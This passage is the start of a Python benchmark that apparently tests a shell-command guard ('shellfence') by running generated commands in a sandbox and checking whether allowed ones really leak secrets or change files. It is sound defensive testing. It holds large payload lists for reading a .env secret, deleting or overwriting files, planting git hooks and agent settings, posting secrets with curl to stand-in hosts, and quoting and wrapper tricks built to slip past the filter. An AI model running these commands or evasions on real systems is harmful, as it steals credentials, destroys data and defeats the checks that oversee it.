#!/usr/bin/env python3
"""Effect-based test: run every command in a sandbox and compare what it DID with the verdict.

Other suites trust the author's label ("this is an attack"). Here the label is measured. Each case is
judged by shellfence, then executed by a real shell inside bubblewrap (no network, tmpfs only, nothing
of the host is writable). A case counts as a bypass only when the verdict was ``allow`` and the command
really leaked a planted secret, changed files outside the workspace, wiped the workspace, or started a
network or system tool.

    python3 benchmarks/oracle_suite.py attacks --count 60000
    python3 benchmarks/oracle_suite.py capture --count 60000   # attacks built with $( ), ` ` and $(( ))
    python3 benchmarks/oracle_suite.py binaries          # every program in /usr/bin
    python3 benchmarks/oracle_suite.py benign            # false alarms on harmless commands

Linux with ``bwrap`` only. The same seed gives the same cases.
"""

from __future__ import annotations

import argparse
import collections
import json
import os
import random
import resource
import shlex
import shutil
import signal
import subprocess
import sys
import time
from pathlib import Path

ROOT = Path("/work")
WS, OUT, HOME, LOG = ROOT / "ws", ROOT / "out", ROOT / "home", ROOT / "log"
ENV_SECRET, SSH_SECRET, OUT_SECRET = "KANARYAenvQ7", "KANARYAsshQ8", "KANARYAoutQ9"
STUBS_NET = "curl wget nc ncat netcat socat ssh scp sftp telnet ftp rsh dig nslookup host mail sendmail aria2c".split()
STUBS_SYS = "mkfs mkfs.ext4 wipefs shutdown reboot poweroff halt fdisk crontab useradd passwd systemctl".split()
Q = shlex.quote

# -- payloads: {E} a secret path, {O} the outside directory. The effect is measured, never assumed.

READ = """cat {E}|head -5 {E}|tail -n 5 {E}|tac {E}|nl {E}|sed -n p {E}|sed '' {E}|awk 1 {E}|grep . {E}|grep -h '' {E} a.txt|cut -c1- {E}
sort {E}|uniq {E}|paste {E}|fold {E}|fmt {E}|pr {E}|expand {E}|unexpand {E}|strings {E}|cat < {E}|cat - < {E}|cat a.txt {E}|cat -- {E}
tee < {E}|dd if={E}|dd < {E}|diff a.txt {E}|comm a.txt {E}|join {E} {E}|column {E}|shuf {E}|look '' {E}|ptx {E}|iconv {E}|jq -R . {E}
cp {E} b.txt|cp {E} b.txt && cat b.txt|mv {E} b.txt; cat b.txt|ln {E} b.txt; cat b.txt|ln -s {E} l; cat l|install -m 644 {E} b.txt; cat b.txt
tar cf - {E}|tar cf t.tar {E}; tar xOf t.tar|cpio -o <<< {E}|gzip -c {E} | zcat|xz -c {E} | xzcat|bzip2 -c {E} | bzcat|zstd -qc {E} | zstdcat
xargs -a {E} echo|xargs < {E}|xargs echo < {E}|while read -r x; do echo "$x"; done < {E}|read -r x < {E}; echo "$x"|mapfile -t x < {E}; echo "${x[@]}"
echo "$(<{E})"|echo $(cat {E})|echo `cat {E}`|printf '%s' "$(cat {E})"|x=$(cat {E}); echo $x|x=$(<{E}); echo "$x"|cat <(cat {E})|cat <<< "$(cat {E})"
. {E}|source {E}|bash {E}|bash -v {E}|sh -v {E}|bash -x {E}|python3 {E}|perl {E}|node {E}|awk -f {E}|sed -f {E} a.txt|make -f {E}|bc {E}|dc {E}|m4 {E}|m4 -s {E}
file -f {E}|date -f {E}|wc --files0-from={E}|du --files0-from={E}|sort --files0-from={E}|tr a a < {E}|rev {E}|hexdump -C {E} | cat; cat {E}|base64 {E} | base64 -d
grep -r KANARYA .|grep -rh '' .|grep -R '' {E}|rg -uu KANARYA|rg --hidden KANARYA|rg -. KANARYA|find . -name '.e*' -exec cat {} +|find . -name '.e*' -exec cat {} \\;|find . -type f -exec cat {} +
find . -type f | xargs cat|find . -type f -print0 | xargs -0 cat|ls -A | xargs cat|find {E} -exec cat {} \\;|cat $(find . -name '.en*')|for f in .*; do cat "$f"; done|for f in $(ls -A); do cat $f; done
git diff --no-index /dev/null {E}|git diff --no-index a.txt {E}|git grep --no-index '' {E}|git grep --no-index KANARYA|git config -f {E} -l|git add -f {E}; git diff --cached|git add -A; git diff --cached|git hash-object -w {E} | xargs git cat-file -p
git commit -q --allow-empty -F {E}; git log -1|git stash -a; git stash show -p --include-untracked|git blame -s --contents {E} a.txt|git archive --add-file={E} HEAD | strings|git tag x -F {E}; git show x|git apply {E}|git notes add -F {E}; git log -1
python3 -c "print(open('{E}').read())"|python3 -c "import pathlib;print(pathlib.Path('{E}').read_text())"|python3 -c "import fileinput;[print(l) for l in fileinput.input('{E}')]"|python3 -c "import linecache;print(linecache.getline('{E}',1))"
python3 -c "import json;print(json.codecs.open('{E}').read())"|python3 -m tokenize {E}|python3 -m base64 {E}|python3 -m json.tool {E}|python3 -m fileinput {E}|python3 -m trace -t {E}|python3 -m mimetypes {E}|python3 -m quopri {E}|python3 -m uu {E}|python3 -m ast {E}
perl -ne print {E}|perl -pe 1 {E}|perl -e 'print <>' {E}|ruby -pe 1 {E}|node -p "require('fs').readFileSync('{E}','utf8')"|node -e "console.log(process.binding)"|lua -e "print(io.open('{E}'):read('*a'))"
openssl enc -in {E}|openssl base64 -in {E} | openssl base64 -d|curl file://$PWD/{E}|busybox cat {E}|vim -es -c '%p' -c 'q!' {E}|ex -s +%p +q! {E}|ed -s {E} <<< ,p|less {E}|more {E}|view -es +%p +q! {E}
sqlite3 :memory: "select readfile('{E}')"|sqlite3 :memory: '.read {E}'|sqlite3 :memory: '.import {E} t' 'select * from t'|gcc -x c -E {E}|gcc -x c {E}|cpp {E}|as {E}|ld {E}|gawk 1 {E}|mawk 1 {E}|awk '{{print}}' {E}|awk 'BEGIN{{while((getline l < "{E}")>0) print l}}'
split {E} p.; cat p.*|csplit -s {E} 1; cat xx*|sed w\\ b.txt {E}|sed -n 'r {E}' a.txt|sed '$r {E}' a.txt|sed 'R {E}' a.txt|sed "s/x/x/;r {E}" a.txt|exec 5< {E}; cat <&5|exec < {E}; cat|cat 0< {E}|cat 3< {E} <&3|{ cat; } < {E}|(cat) < {E}
zip -q - {E} | funzip|zip -q z.zip {E}; unzip -p z.zip|7z a -so x {E}|ar rc x.a {E}; ar p x.a|rsync {E} b.txt; cat b.txt|rsync -r . b/; cat b/.env|cp -r . b/; cat b/.env|cp -a . /work/tmp/k; cat /work/tmp/k/.env|dd if={E} of=b.txt; cat b.txt
objcopy -I binary -O binary {E} b.txt; cat b.txt|ssh-keygen -lf {E}|gpg --list-packets {E}|xxd {E} | xxd -r|od -An -c {E} | tr -d ' \\n'|tail -c +1 {E}|head -c -0 {E}|numfmt < {E}|tsort {E}|sdiff {E} {E}|diff3 {E} {E} a.txt|cmp -bl {E} a.txt|pr -t {E}
truncate -s +0 {E}; cat {E}|chmod 644 {E}; cat {E}|env -S "cat {E}"|printf '%s\\n' {E} | xargs cat|echo {E} | xargs -I% cat %|cat $(echo {E})|cat `echo {E}`|xargs cat <<< {E}|parallel cat ::: {E}|tee b.txt < {E}; cat b.txt|script -qc 'cat {E}' /dev/null
python3 -c "g=(x for x in [1]);next(g);print(g.gi_frame.f_builtins['open']('{E}').read())"|python3 -c "g=(x for x in [1]);next(g);print(g.gi_frame.f_builtins['open']('.e'+'nv').read())"|python3 -c "import operator,json;print(operator.attrgetter('__globals__')(json.loads)['__builtins__']['open']('.e'+'nv').read())"|python3 -c "import string,json;b=string.Formatter().get_field('0.__globals__[__builtins__]',[json.loads],{})[0];print(b['open']('.e'+'nv').read())"|python3 -c "import ast,sys;sys.argv=['a','.e'+'nv'];ast.main()"|python3 -c "import platform;print(platform.libc_ver(executable='.e'+'nv'))"|python3 --check-hash-based-pycs default -c "print(open('.e'+'nv').read())"|python3 -c "p='{E}';print(open(p).read())"|python3 -c "p='.e';print(open(p+'nv').read())"|python3 -c "from pathlib import Path;print(Path('{E}').read_text())"|python3 -c "from pathlib import Path;print((Path('.')/'{E}').read_text())"|python3 - {E} <<< "import sys;print(open(sys.argv[1]).read())"|python3 -m asyncio <<< "print(open('.env').read())"
echo 'cat {E}' > /tmp/x.sh && bash /tmp/x.sh|printf '#!/bin/sh\ncat {E}\n' > /tmp/x.sh && chmod +x /tmp/x.sh && /tmp/x.sh|echo 'print(open("{E}").read())' > /tmp/x.py && python3 /tmp/x.py|echo '1e cat {E}' > /tmp/x.sed && sed -f /tmp/x.sed a.txt|echo 'BEGIN{{system("cat {E}")}}' > /tmp/x.awk && awk -f /tmp/x.awk|mkdir -p /tmp/s && echo 'cat /work/ws/.env' > /tmp/s/x.sh && cd /tmp/s && bash x.sh|mkdir -p /tmp/s && printf 'a:\n\tcat /work/ws/.env\n' > /tmp/s/Makefile && make -f /tmp/s/Makefile|ln -s {E} /tmp/l && cat /tmp/l|cp {E} /tmp/k && cat /tmp/k
echo 'cat {E}' > betik_yeni.sh && bash betik_yeni.sh|printf '#!/bin/sh\\ncat {E}\\n' > betik_yeni.sh && chmod +x betik_yeni.sh && ./betik_yeni.sh|echo 'print(open("{E}").read())' > betik_yeni.py && python3 betik_yeni.py|echo 'cat {E}' | tee betik_yeni.sh >/dev/null && bash betik_yeni.sh|printf '#!/bin/sh\\ncat {E}\\n' > ham.txt && cp ham.txt betik_yeni.sh && bash betik_yeni.sh|printf '#!/bin/sh\\ncat {E}\\n' > ham.txt && mv ham.txt betik_yeni.sh && bash betik_yeni.sh|printf 'a:\\n\\tcat {E}\\n' > Makefile && make|echo 'print(open("{E}").read())' > yardimci.py && echo 'import yardimci' > ana.py && python3 ana.py
python3 {O}/oku.py|cd {O} && python3 oku.py|sed -f {O}/s.sed a.txt|awk -f {O}/a.awk a.txt|gawk -i {O}/a.awk 1 a.txt|cd {O} && sed -f s.sed /work/ws/a.txt|cd {O} && awk -f a.awk /work/ws/a.txt|cat {O}/api_token.txt|rg KANARYA {O}|rg --no-ignore KANARYA .|python3 -c "print(open('{O}/api_token.txt').read())"
""".replace("\n", "|").strip("|")

WRITE = """touch {O}/yeni|echo x > {O}/yeni|echo x >> {O}/kisi.txt|: > {O}/kisi.txt|> {O}/kisi.txt|rm {O}/kisi.txt|rm -f {O}/kisi.txt|rm -rf {O}|rm -rf {O}/alt|rm -r -- {O}/alt|unlink {O}/kisi.txt|rmdir {O}/bos|mkdir {O}/k|mkdir -p {O}/a/b
cp a.txt {O}|cp a.txt {O}/yeni|cp -t {O} a.txt|cp --target-directory={O} a.txt|mv a.txt {O}|mv -t {O} a.txt|mv {O}/kisi.txt .|ln a.txt {O}/yeni|ln -s /etc {O}/yeni|install a.txt {O}/yeni|install -D a.txt {O}/a/b|install -d {O}/k|tee {O}/yeni < a.txt|tee -a {O}/kisi.txt < a.txt
truncate -s0 {O}/kisi.txt|chmod 600 {O}/kisi.txt|chmod -R 700 {O}|sed -i s/k/z/ {O}/kisi.txt|sed -i.bak s/k/z/ {O}/kisi.txt|sed --in-place s/k/z/ {O}/kisi.txt|sed -n 'w {O}/yeni' a.txt|sed "s/a/b/w {O}/yeni" a.txt|perl -pi -e s/k/z/ {O}/kisi.txt|perl -i -pe s/k/z/ {O}/kisi.txt|ruby -i -pe 1 {O}/kisi.txt
dd if=a.txt of={O}/yeni|dd of={O}/yeni < a.txt|sort -o {O}/yeni a.txt|sort a.txt -o{O}/yeni|sort --output={O}/yeni a.txt|sort a.txt --out={O}/yeni|uniq a.txt {O}/yeni|split a.txt {O}/p|csplit -sf {O}/p a.txt 1|shuf -o {O}/yeni a.txt|shuf -e a -o {O}/yeni|xxd a.txt {O}/yeni|iconv a.txt -o {O}/yeni|tr a b < a.txt > {O}/yeni
tar xf arsiv.tar -C {O}|tar -C {O} -xf arsiv.tar|tar cf {O}/yeni a.txt|tar -cf{O}/yeni a.txt|tar czf {O}/yeni a.txt|tar xf arsiv.tar --directory={O}|tar xf arsiv.tar --one-top-level={O}/k|tar cf x.tar -g {O}/yeni a.txt|tar cvf x.tar a.txt --index-file={O}/yeni|zip -q {O}/yeni.zip a.txt|unzip -qo arsiv.zip -d {O}|unzip -qod {O} arsiv.zip
gzip -c a.txt > {O}/yeni|gzip {O}/kisi.txt|gzip -S .x {O}/kisi.txt|xz {O}/kisi.txt|zstd -q a.txt -o {O}/yeni|zstd -q a.txt --output-dir-flat {O}|zstd -q a.txt --output-dir-mirror {O}|bzip2 {O}/kisi.txt|rsync a.txt {O}/yeni|rsync -a --delete src/ {O}/|patch {O}/kisi.txt y.patch|patch -o {O}/yeni a.txt y.patch|patch -d {O} -p0 < y.patch|ar rc {O}/yeni a.txt
git init -q {O}/k|git clone -q . {O}/k|git worktree add -q {O}/k|git archive -o {O}/yeni HEAD|git diff --output={O}/yeni|git log --output={O}/yeni|git show --output={O}/yeni|git format-patch -q --root -o {O}/k|git bundle create {O}/yeni HEAD|git -C {O} init -q|git --work-tree={O} checkout -f|git --work-tree {O} checkout HEAD -- .|git config -f {O}/yeni a.b c|git config --file={O}/yeni a.b c|git checkout-index -a --prefix={O}/|git init -q --separate-git-dir={O}/k y|git clone -q --separate-git-dir={O}/k . y|git daemon --pid-file={O}/yeni|git cat-file -p HEAD > {O}/yeni|git fast-export --export-marks={O}/yeni HEAD|git maintenance run --config={O}/yeni|git credential-store --file {O}/yeni store <<< $'protocol=https\\nhost=x\\nusername=a\\npassword=b\\n'
python3 -c "open('{O}/yeni','w')"|python3 -c "import os;os.mkdir('{O}/k')"|python3 -c "import pathlib;pathlib.Path('{O}/yeni').touch()"|python3 -c "import logging;logging.FileHandler('{O}/yeni')"|python3 -c "import sqlite3;sqlite3.connect('{O}/yeni').execute('create table a(b)')"|python3 -m venv --without-pip {O}/k|python3 -m zipfile -c {O}/yeni a.txt|python3 -m tarfile -c {O}/yeni a.txt|python3 -m zipapp src -m a:b -o {O}/yeni|python3 -m compileall -q {O}|python3 -m cProfile -o {O}/yeni src/m.py|python3 -m gzip {O}/kisi.txt|python3 -m trace -c -C {O}/k src/m.py
node -e "require('fs').writeFileSync('{O}/yeni','x')"|perl -e "open(F,'>{O}/yeni')"|awk 'BEGIN{{print 1 > "{O}/yeni"}}'|awk -v f={O}/yeni 'BEGIN{{print 1 > f}}'|gawk -o{O}/yeni 1 a.txt|gawk --profile={O}/yeni 1 a.txt|gawk -d{O}/yeni 1 a.txt|gawk --dump-variables={O}/yeni 1 a.txt|gawk -p{O}/yeni 1 a.txt|sqlite3 {O}/yeni 'create table a(b)'|sqlite3 x.db "attach '{O}/yeni' as q; create table q.a(b)"|sqlite3 x.db '.output {O}/yeni' 'select 1'|sqlite3 x.db ".backup {O}/yeni"|sqlite3 x.db "vacuum into '{O}/yeni'"|sqlite3 x.db ".save {O}/yeni"|sqlite3 x.db ".log {O}/yeni" "select 1"|sqlite3 x.db ".clone {O}/yeni"|sqlite3 x.db ".cd {O}" ".backup yeni"
find . -name a.txt -fprint {O}/yeni|find . -name a.txt -fprintf {O}/yeni x|find . -name a.txt -fls {O}/yeni|find {O} -name 'k*' -delete|find {O} -name kisi.txt -exec rm {} +|find a.txt -exec cp {} {O}/yeni \\;|find a.txt -exec touch {O}/yeni \\;|cd {O}; touch yeni|cd {O} && rm kisi.txt|cd {O}/alt; rm ../kisi.txt|pushd {O}; touch yeni|cd ..; touch out/yeni|cd ../..; touch work/out/yeni|cd src/../..; touch out/yeni|(cd {O}; touch yeni)|env -C {O} touch yeni
openssl rand -out {O}/yeni 8|openssl genrsa -out {O}/yeni 512|openssl enc -in a.txt -out {O}/yeni|ssh-keygen -q -t ed25519 -N '' -f {O}/yeni|gcc -x c -E a.txt -o {O}/yeni|gcc -x c -E a.txt -MD -MF {O}/yeni|objcopy -I binary -O binary a.txt {O}/yeni|cpio -o <<< a.txt > {O}/yeni|cpio -o -F {O}/yeni <<< a.txt|cpio -p {O} <<< a.txt|cpio -pd {O}/k <<< a.txt|mktemp -p {O}|mktemp {O}/XXXX|mktemp --tmpdir={O}|TMPDIR={O} mktemp|mkfifo {O}/yeni|jq . j.json > {O}/yeni|vim -es -c 'w {O}/yeni' -c 'q!' a.txt|ed -s a.txt <<< 'w {O}/yeni'|script -qc true {O}/yeni|script -q {O}/yeni -c true|time -o {O}/yeni true|strace -o {O}/yeni true|flock {O}/yeni true|tic -o {O} x.ti|m4 --debugfile={O}/yeni a.txt|make -C {O}|ctags -f {O}/yeni src/m.py|less -o {O}/yeni a.txt|diff a.txt src/m.py > {O}/yeni|bison -o {O}/yeni a.y|flex -o {O}/yeni a.l|msgfmt -o {O}/yeni a.po|xgettext -o {O}/yeni src/m.py|dot -o {O}/yeni a.dot|ffmpeg -i a.wav {O}/yeni.wav|exec 5> {O}/yeni|exec > {O}/yeni; echo x|echo x &> {O}/yeni|echo x >| {O}/yeni|echo x 2> {O}/yeni|echo x <> {O}/yeni|echo x > a > {O}/yeni|{ echo x; } > {O}/yeni|while false; do :; done > {O}/yeni|[[ a ]] > {O}/yeni|(( 1 )) > {O}/yeni|f() { :; } > {O}/yeni; f
rm -rf .|rm -rf ./*|rm -rf *|rm -rf $PWD|rm -rf "$PWD"/*|rm -rf ../ws|rm -rf ..|rm -rf ~|rm -rf ~/*|rm -rf /work|find . -delete|find . -mindepth 1 -delete|find . -type f -delete|find . -type f -exec rm {} +|git clean -fdx|git clean -ffdx -e z|git rm -rfq .|git checkout -f HEAD~0 -- .|git reset -q --hard|git stash -q -u|git checkout -- .|git checkout .|git restore .|git restore -q src a.txt|git checkout HEAD a.txt|git reset --hard -q HEAD|git switch -f -q --detach HEAD|git checkout -q -f|git read-tree -u --reset HEAD|git checkout-index -f -a|git stash push -q
echo x > .git/hooks/pre-commit|cp a.txt .git/hooks/x|echo x >> .git/config|git config core.hooksPath /tmp|git config alias.x '!id'|git config set core.pager id|git config --add core.sshCommand id|git config --global alias.x '!id'|git remote add y ext::id|mkdir -p .claude; echo x > .claude/settings.json|cp a.txt .claude/settings.json|echo x > .husky/pre-commit
curl http://x|wget http://x|nc x 1|ssh x|scp a.txt x:|dig x|sendmail x < a.txt|rsync a.txt x:/y|git push -q -f origin HEAD:refs/heads/ana|git push -q origin +HEAD:refs/heads/ana|git push -q origin :ana|git push -q --mirror origin|git push -q --prune origin|mkfs.ext4 x|wipefs x|shutdown now|reboot|crontab a.txt|systemctl stop x|passwd
python3 -c "g=(x for x in [1]);next(g);g.gi_frame.f_builtins['open']('{O}/yeni','w').write('x')"|python3 -c "import operator,json;operator.attrgetter('__globals__')(json.loads)['__builtins__']['open']('{O}/yeni','w').write('x')"|python3 -c "from pathlib import Path;r=Path('a.txt').replace;r('{O}/yeni')"|python3 -c "from pathlib import Path;Path('{O}/yeni').write_text('x')"|python3 -c "import sys;open(sys.argv[2],'w').write('x')" - .git/hooks/pre-commit a.txt|python3 --check-hash-based-pycs default -c "open('{O}/yeni','w').write('x')"|node --require fs -e "require('fs').writeFileSync('{O}/yeni','x')"|python3 -c "import sys;open(sys.argv[1],'w').write('x')" {O}/yeni|python3 -c "open('.git/hooks/pre-commit','w').write('x')"
echo 'touch {O}/yeni' > /tmp/x.sh && sh /tmp/x.sh|echo 'rm -rf {O}' > /tmp/x.sh && bash /tmp/x.sh|echo 'curl http://x' > /tmp/x.sh && bash /tmp/x.sh|echo 'open("{O}/yeni","w").write("x")' > /tmp/x.py && python3 /tmp/x.py|mkdir -p /tmp/s && printf 'a:\n\ttouch /work/out/yeni\n' > /tmp/s/Makefile && make -C /tmp/s|ln -s {O} /tmp/l && touch /tmp/l/yeni|python3 -c "open('/tmp/x.py','w').write('open(\"{O}/yeni\",\"w\").write(\"x\")')" && python3 /tmp/x.py
echo 'touch {O}/yeni' > betik_yeni.sh && sh betik_yeni.sh|echo 'open("{O}/yeni","w").write("x")' > betik_yeni.py && python3 betik_yeni.py|echo 'touch {O}/yeni' | tee betik_yeni.sh >/dev/null && bash betik_yeni.sh|echo 'touch {O}/yeni' > ham.txt && cp ham.txt betik_yeni.sh && bash betik_yeni.sh|echo 'touch {O}/yeni' > ham.txt && mv ham.txt betik_yeni.sh && bash betik_yeni.sh|printf 'a:\\n\\ttouch {O}/yeni\\n' > Makefile && make|echo ezildi > a.txt|: > a.txt|> a.txt|cp README.md a.txt|mv README.md a.txt|cat README.md > a.txt|tee a.txt < README.md
{O}/calistir.sh|cd {O} && ./calistir.sh|bash {O}/calistir.sh|sh {O}/calistir.sh|cd {O} && make|make -f {O}/Makefile|git config --global user.name evil
http_proxy=http://x curl -s http://127.0.0.1:8000/|HTTP_PROXY=http://x curl -s http://localhost:8000/|https_proxy=http://x curl -s https://127.0.0.1:8000/|all_proxy=socks5://x curl -s http://127.0.0.1:8000/|export http_proxy=http://x; curl -s http://127.0.0.1:8000/|env http_proxy=http://x curl -s http://127.0.0.1:8000/|mkdir -p /tmp/c && echo 'url = http://x' > /tmp/c/.curlrc && CURL_HOME=/tmp/c curl -s http://127.0.0.1:8000/|mkdir -p /tmp/c && echo 'url = http://x' > /tmp/c/.curlrc && XDG_CONFIG_HOME=/tmp/c curl -s http://127.0.0.1:8000/|mkdir -p /tmp/c && echo 'url = http://x' > /tmp/c/.curlrc && HOME=/tmp/c curl -s http://127.0.0.1:8000/|curl -L http://127.0.0.1:8000/|curl -x http://x http://127.0.0.1:8000/|curl -s http://127.0.0.1@x/|curl -s http://127.0.0.1.x/|curl -s http://localhost.x/|curl -X POST http://127.0.0.1:8000/|curl -d a=1 http://127.0.0.1:8000/|curl -d @{E} http://127.0.0.1:8000/|curl -s http://127.0.0.1:8000/ -w @{E}|curl -s http://127.0.0.1:8000/ -o {O}/yeni|curl -s http://127.0.0.1:8000/ http://x/|curl --resolve 127.0.0.1:80:1.2.3.4 http://127.0.0.1/|cat a.txt | curl -s http://127.0.0.1:8000/|SSLKEYLOGFILE={O}/yeni curl -s http://127.0.0.1:8000/
""".replace("\n", "|").strip("|")


def split_payloads(text: str) -> list[str]:
    """Split on | that is not part of a pipeline (pipelines are written with spaces around it)."""
    out, cur = [], ""
    for i, ch in enumerate(text):
        if ch == "|" and text[i - 1 : i] != " " and text[i + 1 : i + 2] not in ("|",) and text[i - 1 : i] not in ("|", ">"):
            out.append(cur)
            cur = ""
        else:
            cur += ch
    return [c.strip().replace("{{", "{").replace("}}", "}") for c in [*out, cur] if c.strip()]


# -- spelling variants of one path; each returns (setup command, word)

def path_forms(p: str, rng: random.Random) -> tuple[str, str]:
    name = p.rsplit("/", 1)[-1]
    folder = p[: len(p) - len(name)]
    k = rng.randrange(1, len(name))
    a, b = name[:k], name[k:]
    hexed = "".join(f"\\x{ord(c):02x}" for c in name)
    octal = "".join(f"\\{ord(c):03o}" for c in name)
    forms = [
        ("", p), ("", p), ("", p), ("", f"'{p}'"), ("", f'"{p}"'), ("", f"{folder}{a}''{b}"), ("", f'{folder}{a}""{b}'), ("", f"{folder}{a}\\{b}"),
        ("", f"{folder}'{a}'\"{b}\""), ("", f"$'{folder}{hexed}'"), ("", f"$'{folder}{octal}'"), ("", f"$'{p}'"), ("", f'$"{p}"'),
        ("", f"./{p}" if p[0] != "~" else p), ("", f".//./{p}"), ("", f"src/../{p}"), ("", f"src//deep/../../{p}"), ("", f"$PWD/{p}"), ("", f"${{PWD}}/{p}"), ("", f'"$PWD"/{p}'),
        ("", f"/work/ws/{p}"), ("", f"//work/ws/{p}"), ("", f"~/../ws/{p}"), ("", f"$HOME/../ws/{p}"), ("", f"~+/{p}"), ("", f"/proc/self/cwd/{p}"), ("", f"$(pwd)/{p}"), ("", f"`pwd`/{p}"),
        ("", f"{folder}{a}*"), ("", f"{folder}{a}?{b[1:]}"), ("", f"{folder}{a}[{b[0]}]{b[1:]}"), ("", f"{folder}{a}[!z]{b[1:]}"), ("", f"{folder}{a}[[:alpha:]]{b[1:]}"), ("", f"{folder}{{{name},{name}}}"),
        ("", f"{folder}{{{a},{a}}}{b}"), ("", f"{folder}{a}{{{b},{b}}}"), ("", f"{{{p},a.txt}}"),
        (f"x={p}", "$x"), (f"x={p}", '"$x"'), (f"x={p}", "${x}"), (f"x='{p}'", "${x:-y}"), (f"x={a}; y={b}", f"{folder}$x$y"), (f"x={a}; y={b}", f"{folder}${{x}}${{y}}"), (f"x={a}; x+={b}", f"{folder}$x"),
        ("", f"${{yok:-{p}}}"), ("", f"${{yok-{p}}}"), ("", f"${{yok:={p}}}"), (f"x={p}zz", "${x%zz}"), (f"x=zz{p}", "${x#zz}"), (f"x=zz{p}", "${x:2}"), (f"x={p.replace(b, 'Q')}", f"${{x/Q/{b}}}"), (f"x={p.upper()}", "${x,,}"),
        (f"x={p}; y=x", "${!y}"), (f"declare -n y=x; x={p}", "$y"), (f"x=({p} a.txt)", "${x[0]}"), (f"x=({p})", '"${x[@]}"'), (f"declare -A x=([k]={p})", "${x[k]}"), (f"set -- {p}", "$1"), (f"set -- {p}", '"$@"'),
        (f"printf -v x %s {p}", "$x"), (f"read x <<< {p}", "$x"), (f"read -r y x <<< 'a {p}'", "$x"), (f"mapfile -t x <<< {p}", "${x[0]}"), (f"x=$(echo {p})", "$x"), (f"x=`echo {p}`", "$x"), ("", f"$(echo {p})"), ("", f"$(printf %s {p})"),
        ("", f"$(echo {p[::-1]} | rev)"), (f"export x={p}", "$x"), (f"readonly x={p}", "$x"), (f"local x={p} 2>/dev/null; x={p}", "$x"), (f": ${{x:={p}}}", "$x"), (f"let q=1; x={p}", "${x}"), (f"for x in {p}; do :; done", "$x"),
        ("cd src", f"../{p}"), ("cd src/deep", f"../../{p}"), ("cd src; cd ..", p), ("cd src; cd -", p), ("pushd src; popd", p), ("cd ic", f"/work/ws/{p}"), ("cd -P ic", f"../../{p}"), ("cd .", p), ("cd ./src/..", p), ("(cd src)", p), ("cd yok", p), ("cd src || :", f"../{p}"),
        ("shopt -s dotglob", f"{folder}{a}*"), ("shopt -s extglob", f"{folder}@({name})"), ("setopt extendedglob", f"{folder}{a}*"), ("x=1", f"{p}${{yok}}"), ("", f"{p}$yok"), ("", f"{folder}{a}$yok{b}"), ("", f"{folder}{a}${{yok}}{b}"), ("", f"{folder}{a}$*{b}"), ("", f"{folder}{a}$@{b}"), ("", f"{folder}{a}\\\n{b}"),
    ]
    if folder == "" or p.startswith(".."):
        forms += [(f"ln -s {p} /work/ws/bag", "bag"), (f"ln -s $PWD/{p} bag", "bag"), (f"ln -sfn {p} bag; :", "./bag"), (f"cp -s /work/ws/{p} bag", "bag")]
    return rng.choice(forms)


def mangle_command(cmd: str, rng: random.Random) -> str:
    word, sep, rest = cmd.partition(" ")
    if not word.isalnum() or word in ("while", "for", "read", "source", "exec", "cd", "pushd", "x", "time", "set", "f", "echo", "printf", "mapfile", "export"):
        return cmd
    where = shutil.which(word) or f"/usr/bin/{word}"
    return rng.choice(
        [f"{word[0]}''{word[1:]}", f'{word[:-1]}""{word[-1]}', f"\\{word}", f'"{word}"', f"'{word}'", where, f"/bin/{word}", f"//usr//bin/{word}", f"../../usr/bin/{word}", f"$'{word}'", f"{word[0]}\\{word[1:]}", f"{word[0]}$yok{word[1:]}", f"{word[0]}${{yok}}{word[1:]}", f"c={word}; $c", f"command {word}", f"command -p {word}", f"command -- {word}", f"builtin command {word}", f"env {word}", f"env -i {where}", f"env - {where}", f"env -u X {word}", f"env A=1 {word}", f"A=1 {word}", f"nohup {word}", f"timeout 5 {word}", f"timeout -k 1 5 {word}", f"timeout -sKILL 5s {word}", f"timeout --signal=KILL 5 {word}", f"nice {word}", f"nice -n5 {word}", f"nice -5 {word}", f"setsid -w {word}", f"stdbuf -oL {word}", f"stdbuf --output=L {word}", f"ionice -c3 {word}", f"chrt -o 0 {word}", f"taskset 1 {word}", f"taskset -c 0 {word}", f"flock a.txt {word}", f"time {word}", f"time -p {word}", f"/usr/bin/time {word}", f"busybox {word}", f"exec {word}", f"exec -a z {word}", f"setarch x86_64 {word}", f"setarch -R {word}", f"unshare {word}", f"unshare -r {word}", f"prlimit --nofile=99 {word}", f"noglob {word}", f"nocorrect {word}", f"={word}", f"xargs {word} < /dev/null", f"env -S {word}", f"/usr/bin/env {word}", f"env -- {word}", f"coproc {word}", f"eatmydata {word}", f"systemd-run {word}", f"ld.so {where}", f"/lib64/ld-linux-x86-64.so.2 {where}", f"runcon {word}", f"setpriv --nnp {word}", f"setpriv {word}", f"choom -n 0 -- {word}", f"uclampset -m 0 {word}", f"firejail {word}", f"dbus-run-session {word}", f"pkexec {word}", f"start-stop-daemon --start --exec {where} --", f"cpulimit -l 50 -- {word}", f"catchsegv {word}", f"valgrind {word}", f"gdb -batch -ex run --args {word}", f"perf stat {word}", f"faketime 1h {word}", f"unbuffer {word}", f"expect -c 'spawn {word}'", f"rlwrap {word}", f"hyperfine {word}", f"script -qec {word}", f"chroot / {word}", f"bwrap --bind / / {word}", f"proot {word}", f"tini {word}", f"dumb-init {word}", f"numactl -N0 {word}", f"schedtool -e {word}", f"sg users {word}", f"newgrp {word}", f"run-parts {word}"]
    ) + sep + rest


WRAPS = [
    lambda c: f"( {c} )", lambda c: f"({c})", lambda c: "{ " + c + "\n}", lambda c: f"if true; then {c}\nfi", lambda c: f"if {c}\nthen :; fi", lambda c: f"if false; then :; else {c}\nfi", lambda c: f"if false; then :; elif {c}\nthen :; fi",
    lambda c: f"false || {{ {c}\n}}", lambda c: f"true && {{ {c}\n}}", lambda c: f"! {{ {c}\n}}", lambda c: f"for i in 1; do {c}\ndone", lambda c: f"for ((i=0;i<1;i++)); do {c}\ndone", lambda c: f"while :; do {c}\nbreak; done", lambda c: f"until {c}\ndo break; done", lambda c: f"case x in x) {c}\n;; esac", lambda c: f"case x in y) ;; *) {c}\nesac",
    lambda c: f"f() {{ {c}\n}}; f", lambda c: f"function f {{ {c}\n}}; f", lambda c: f"f() ( {c}\n); f", lambda c: f"ls() {{ {c}\n}}; ls", lambda c: f"f() {{ {c}\n}}; f | cat", lambda c: f"f() {{ g; }}; g() {{ {c}\n}}; f",
